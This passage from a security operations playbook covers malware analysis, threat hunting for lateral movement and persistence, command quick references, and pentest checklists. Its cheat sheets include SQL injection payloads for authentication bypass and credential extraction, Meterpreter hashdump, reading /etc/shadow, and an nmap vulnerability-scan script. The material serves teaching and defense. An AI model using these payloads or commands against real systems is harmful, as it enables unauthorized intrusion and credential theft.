□ Isolate infected system
□ Document system state
□ Collect sample safely
□ Create hash (MD5, SHA256)
□ Check VirusTotal
□ Set up analysis environment
```

#### Phase 2: Static Analysis
```bash
# File information
file malware.exe
exiftool malware.exe
strings malware.exe | grep -i "http\|ip\|password\|registry"

# PE analysis (Windows executables)
python3 -c "import pefile; print(pefile.PE('malware.exe').dump_info())"   # pefile is a Python library, not a CLI
peframe malware.exe

# Hash calculation
md5sum malware.exe
sha256sum malware.exe

# VirusTotal check
# Upload hash, not file (to avoid submission)
```

#### Phase 3: Behavioral Analysis (Sandbox)
```text
# Recommended sandboxes:
- CAPEv2 / Cuckoo3 (Cuckoo Sandbox 2.x is legacy and unmaintained)
- Any.run
- Joe Sandbox
- Hybrid Analysis

# Monitor:
□ File system changes
□ Registry modifications
□ Network connections
□ Process creation
□ Dropped files
□ Persistence mechanisms
```

#### Phase 4: Network Analysis
```bash
# Capture traffic
tcpdump -i eth0 -w malware_traffic.pcap

# Analyze
wireshark malware_traffic.pcap

# Look for:
- C2 servers
- Downloaded payloads
- Exfiltrated data
- Domain names
- IP addresses
```

#### Phase 5: Dynamic Analysis
```bash
# Windows monitoring
# Process Monitor (Procmon)
# Process Explorer
# Regshot (before/after)
# Wireshark
# Fakenet-NG (network simulation)

# Linux monitoring
strace ./malware
ltrace ./malware
tcpdump -i any -w capture.pcap &
./malware
```

#### Indicators Of Compromise (IOCs)
```text
Extract and document:
□ File hashes
□ IP addresses
□ Domain names
□ URLs
□ Email addresses
□ Registry keys
□ File paths
□ Mutex names
□ Service names
□ User agents
```

<a id="threat-hunting-playbooks"></a>
## 🎯 Threat Hunting Playbooks

### Playbook 10: Lateral Movement Hunting

#### Hunt Hypothesis
"Attackers who have gained initial access will attempt lateral movement using SMB, WMI, or PSExec"

#### Data Sources
- Windows Event Logs (Security, System, PowerShell)
- Network traffic (NetFlow, Zeek)
- EDR telemetry
- Sysmon logs

#### Hunting Queries

##### Windows Event Logs
```powershell
# Logon Type 3 (Network logon)
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4624} | Where-Object {$_.Message -like "*Logon Type:			3*"}

# Admin share access
Get-WinEvent -FilterHashtable @{LogName='Security';ID=5140} | Where-Object {$_.Message -match '\\C\$|\\ADMIN\$'}

# Service creation (PSExec indicator)
Get-WinEvent -FilterHashtable @{LogName='System';ID=7045} | Where-Object {$_.Message -like "*PSEXESVC*"}

# PowerShell script block logging (4104; includes remoting activity when enabled)
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';ID=4104}
```

##### Sysmon Queries
```powershell
# Process creation
# Event Log XPath has no contains(); filter by ID in XPath and match text in PowerShell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -FilterXPath "*[System[EventID=1]]" | Where-Object { $_.Message -match 'CommandLine:.*\\\\' }

# Network connections to internal IPs
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" | Where-Object {$_.Id -eq 3 -and $_.Message -match "192.168"}
```

#### Anomaly Detection
```bash
# Unusual authentication patterns
- Authentication from workstation to workstation
- Authentication outside business hours
- Multiple failed then successful authentication
- Privileged account used from workstation

# Network anomalies
- Internal port scanning
- Unusual SMB traffic
- WMI queries across network
- Large data transfers between workstations
```

#### Response Actions
```text
If lateral movement detected:
□ Isolate affected systems
□ Reset credentials
□ Hunt for additional compromised systems
□ Analyze attacker techniques
□ Implement detection rules
□ Update defensive tools
```

---

### Playbook 11: Persistence Mechanism Hunting

#### Common Persistence Locations

##### Windows Registry
```powershell
# Check autorun keys
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce

# Startup folder redirection (User Shell Folders "Startup" value)
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders"

# Winlogon
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

##### Scheduled Tasks
```powershell
# List all scheduled tasks
schtasks /query /fo LIST /v

# Filter suspicious
schtasks /query /fo LIST /v | findstr /i /c:"TaskName" /c:"Author" /c:"Task To Run"

# Tasks whose principal is not SYSTEM
Get-ScheduledTask | Where-Object {$_.Principal.UserId -ne "SYSTEM"}
```

##### Services
```powershell
Get-CimInstance -ClassName Win32_Service |
    Select-Object Name, DisplayName, StartMode, State, PathName
```

Review service paths with the installed binaries and the actual file and directory ACLs. An unexpected path is a lead that requires corroboration.

##### WMI Event Subscriptions
```powershell
# List WMI subscriptions
Get-WmiObject -Namespace root\subscription -Class __EventFilter
Get-WmiObject -Namespace root\subscription -Class __EventConsumer
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding
```

#### Linux Persistence

##### Cron Jobs
```bash
# Check cron for all users
for user in $(cut -f1 -d: /etc/passwd); do echo "### Cron for $user ###"; crontab -u $user -l; done

# System cron
cat /etc/crontab
ls -la /etc/cron.*
```

##### Init Scripts
```bash
# Check startup scripts
ls -la /etc/init.d/
ls -la /etc/systemd/system/
systemctl list-unit-files

# Check rc.local
cat /etc/rc.local
```

##### SSH Keys
```bash
# Check authorized_keys
find / -name authorized_keys 2>/dev/null
cat ~/.ssh/authorized_keys
```

<a id="quick-reference-cards"></a>
## ⚡ Quick Reference Cards

### Linux Command Quick Reference
```bash
# System Information
uname -a                    # Kernel version
cat /etc/*release           # OS version
hostname                    # Hostname
ifconfig / ip a            # IP address

# User Information
whoami                      # Current user
id                         # User ID and groups
who / w                    # Logged in users
last                       # Login history

# File Operations
find / -name file.txt      # Find file
find / -perm -4000         # Find SUID files
grep -r "text" /path       # Recursive search
ls -la                     # List with permissions

# Network
netstat -tulpn            # Listening ports
ss -tulpn                 # Socket statistics
ps aux                    # Running processes
top / htop                # Process monitoring

# Privilege Escalation
sudo -l                   # Sudo privileges
cat /etc/passwd           # User accounts
cat /etc/shadow           # Password hashes
```

### Windows Command Quick Reference
```cmd
# System Information
systeminfo                 # System details
hostname                   # Computer name
ipconfig /all             # Network configuration
whoami /all               # Current user info

# User Information
net user                  # Local users
net localgroup           # Local groups
net user username        # User details
net group /domain        # Domain groups

# Network
netstat -ano             # Network connections
route print              # Routing table
arp -a                   # ARP cache

# Process Information
tasklist                 # Running processes
wmic process list        # Process details (WMIC removed from supported Windows 11; use Get-CimInstance Win32_Process)
schtasks /query         # Scheduled tasks

# Services
sc query                 # Service status
wmic service list brief  # Service details (or Get-CimInstance Win32_Service)
```

### Metasploit Quick Reference
```bash
# Basic Commands
search cve:2017         # Search exploits
use exploit/path        # Select module
show options            # View settings
set OPTION value        # Set option
run / exploit          # Execute

# Meterpreter
sysinfo                 # System info
getuid                  # Current user
ps                      # Processes
shell                   # Command shell
download file           # Download file
upload file             # Upload file
screenshot              # Take screenshot
hashdump                # Dump hashes
```

### SQL Injection Quick Reference
```sql
# Authentication Bypass
' OR '1'='1'--
admin'--
' OR 1=1#

# Union Attack
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT username,password FROM users--

# Database Enumeration
' UNION SELECT table_name FROM information_schema.tables--
' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--

# Time-Based Blind
' OR SLEEP(5)--
'; WAITFOR DELAY '00:00:05'--
```

<a id="automation-scripts"></a>
## 💻 Automation Scripts

### Network Scanner Script
```bash
#!/bin/bash
# Quick network scanner

TARGET=$1
PORTS="21,22,23,25,80,443,445,3306,3389,8080"

echo "[*] Scanning $TARGET"

# Quick scan
echo "[*] Running quick port scan..."
nmap -sS -T4 -p $PORTS $TARGET -oN quick_scan.txt

# Service detection
echo "[*] Running service detection..."
nmap -sV -sC -p $PORTS $TARGET -oN service_scan.txt

# Vulnerability scan
echo "[*] Running vulnerability scan..."
nmap --script vuln -p $PORTS $TARGET -oN vuln_scan.txt

echo "[+] Scans complete!"
echo "[+] Results saved to:"
echo "    - quick_scan.txt"
echo "    - service_scan.txt"
echo "    - vuln_scan.txt"
```

### Log Analysis Script
```bash
#!/bin/bash
# Failed SSH login analysis

LOG_FILE="/var/log/auth.log"

echo "[*] Analyzing failed SSH logins..."

echo "[*] Top 10 attacking IPs:"
grep "Failed password" $LOG_FILE | grep -oE 'from [0-9a-fA-F:.]+' | awk '{print $2}' | sort | uniq -c | sort -nr | head -10

echo ""
echo "[*] Top 10 targeted usernames:"
grep "Failed password" $LOG_FILE | grep -oE 'for (invalid user )?[^ ]+' | awk '{print $NF}' | sort | uniq -c | sort -nr | head -10

echo ""
echo "[*] Last 100 failed SSH logins:"
grep "Failed password" $LOG_FILE | tail -n 100
```

<a id="checklist-templates"></a>
## ☑️ Checklist Templates

### Pre-Engagement Checklist
```text
□ Scope of work defined
□ Authorization letter signed
□ Rules of engagement documented
□ Testing windows agreed
□ Emergency contacts obtained
□ Insurance verified
□ Legal review completed
□ Non-disclosure agreement signed
□ Statement of work finalized
□ Kickoff meeting scheduled
```

### Post-Test Checklist
```text
□ All access removed
□ Testing tools removed from systems
□ Evidence securely stored
□ Logs reviewed
□ Report drafted
□ Findings validated
□ Report reviewed by second tester
□ Client debrief scheduled
□ Remediation timeline discussed
□ Follow-up retest scheduled (if needed)
```

<a id="emergency-response-contacts"></a>
## 🚨 Emergency Response Contacts

### Incident Response Team Template
```text
Primary Contact:
Name: _______________
Phone: ______________
Email: ______________

Secondary Contact:
Name: _______________
Phone: ______________
Email: ______________

Legal Counsel:
Name: _______________
Phone: ______________
Email: ______________

Management:
Name: _______________
Phone: ______________
Email: ______________

External Resources:
Forensics Firm: _______________
Incident Response Firm: _______________
Law Enforcement Contact: _______________
```

---

*These playbooks should be customized for your specific environment and regularly updated based on lessons learned and evolving threats.*

<a id="related-files"></a>
## 📎 See Also

- [README.md](README.md) - PlayBooks section index
- [GitHub Security Playbooks & DevSecOps Resources](./GitHubPlaybooks.md)
- [Threat Hunting](../IncidentResponse/threat-hunting.md): looking for activity that no alert has raised

---

<!-- guide-footer -->
[Section Index](./README.md) | [Master Index](../README.md) | [Start Here](../START_HERE.md) | [Documentation Index](../DOCUMENTATION_INDEX.md) | [Legal Notice](../LEGAL.md)
<!-- /guide-footer -->
